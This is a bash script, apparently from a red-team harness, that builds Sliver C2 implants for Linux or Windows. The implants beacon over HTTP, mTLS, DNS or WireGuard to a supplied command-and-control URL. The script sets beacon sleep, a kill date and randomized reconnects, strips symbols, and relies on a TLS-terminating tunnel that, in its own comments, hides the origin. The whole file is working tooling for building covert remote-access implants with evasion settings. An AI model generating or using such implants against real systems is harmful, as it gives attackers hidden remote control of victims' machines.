#!/usr/bin/env bash
# sliver-profile.sh — build an implant that matches the OPSEC envelope in harness/opsec.yaml.
#
#   scripts/sliver-profile.sh <tag> <c2-url> [--os linux|windows] [--proto http|mtls|dns|wg] [--stage]
#
# Sliver 1.8.x has no --https on generate: for the https profile we generate --http and let the
# tunnel terminate TLS, which is also what hides the origin. Sleep is -j, kill date is --limit-datetime,
# and jitter is approximated with --strategy r (random reconnect spread) because the flag was removed.
set -uo pipefail
ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
TAG="${1:?usage: sliver-profile.sh <tag> <c2-url> [--os] [--proto] [--stage]}"
C2="${2:?c2 url}"
shift 2
OS_VALUE=linux; PROTO=http; STAGED=0
while [ $# -gt 0 ]; do
  case "$1" in
    --os) OS_VALUE="$2"; shift ;;
    --proto) PROTO="$2"; shift ;;
    --stage) STAGED=1 ;;
  esac; shift
done

OPSEC="$ROOT/harness/opsec.yaml"
SLEEP="$(grep -E '^  sleep_s:' "$OPSEC" | grep -oE '[0-9]+' | head -1)"; SLEEP="${SLEEP:-60}"
KILLD="$(grep -oE 'kill_date_days: [0-9]+' "$OPSEC" | grep -oE '[0-9]+')"; KILLD="${KILLD:-7}"
KILLDATE="$(date -u -d "+${KILLD} days" +%Y-%m-%dT%H:%M:%SZ)"

OUT="$ROOT/artifacts/_c2"; mkdir -p "$OUT"
HOSTPART="${C2#*://}"; HOSTPART="${HOSTPART%%/*}"
BIN="$OUT/implant-$TAG-$OS_VALUE"
[ "$OS_VALUE" = windows ] && BIN="$BIN.exe"
RC="$OUT/profile-$TAG.rc"

# keep the sleep inside a sane band and spread reconnects (jitter stand-in)
JITTERED=$(( SLEEP + (RANDOM % (SLEEP/2 + 1)) ))

{
  echo "use implant"
  case "$PROTO" in
    http|https)
      case "$HOSTPART" in
        *:*) TARGET="$HOSTPART" ;;
        *) TARGET="$HOSTPART:80" ;;  # plaintext to the tunnel front, which terminates TLS
      esac
      echo "generate --http $TARGET --os $OS_VALUE --arch amd64 -j $JITTERED --strategy r -w $KILLDATE -N $TAG --skip-symbols --save $BIN $([ "$STAGED" = 1 ] && echo --format shared)" ;;
    mtls)
      echo "generate --mtls $HOSTPART --os $OS_VALUE --arch amd64 -j $JITTERED --strategy r -w $KILLDATE -N $TAG --skip-symbols --save $BIN $([ "$STAGED" = 1 ] && echo --format shared)" ;;
    dns)
      echo "generate --dns $HOSTPART --os $OS_VALUE --arch amd64 -j $JITTERED -w $KILLDATE -N $TAG --skip-symbols --save $BIN" ;;
    wg)
      echo "generate --wg $HOSTPART --os $OS_VALUE --arch amd64 -j $JITTERED --strategy r -w $KILLDATE -N $TAG --save $BIN" ;;
    *) echo "unknown proto $PROTO" >&2; exit 2 ;;
  esac
} > "$RC"

echo "profile: $RC"
sed -n '2p' "$RC"
rm -f "$BIN"
sliver-client --rc "$RC" 2>&1 | tr '\r' '\n' | grep -vE 'Compiling|^$|Symbol obfuscation' | tail -3
if [ -s "$BIN" ]; then
  ls -lh "$BIN"; echo "OK $BIN"
else
  echo "BUILD FAILED" >&2; exit 1
fi
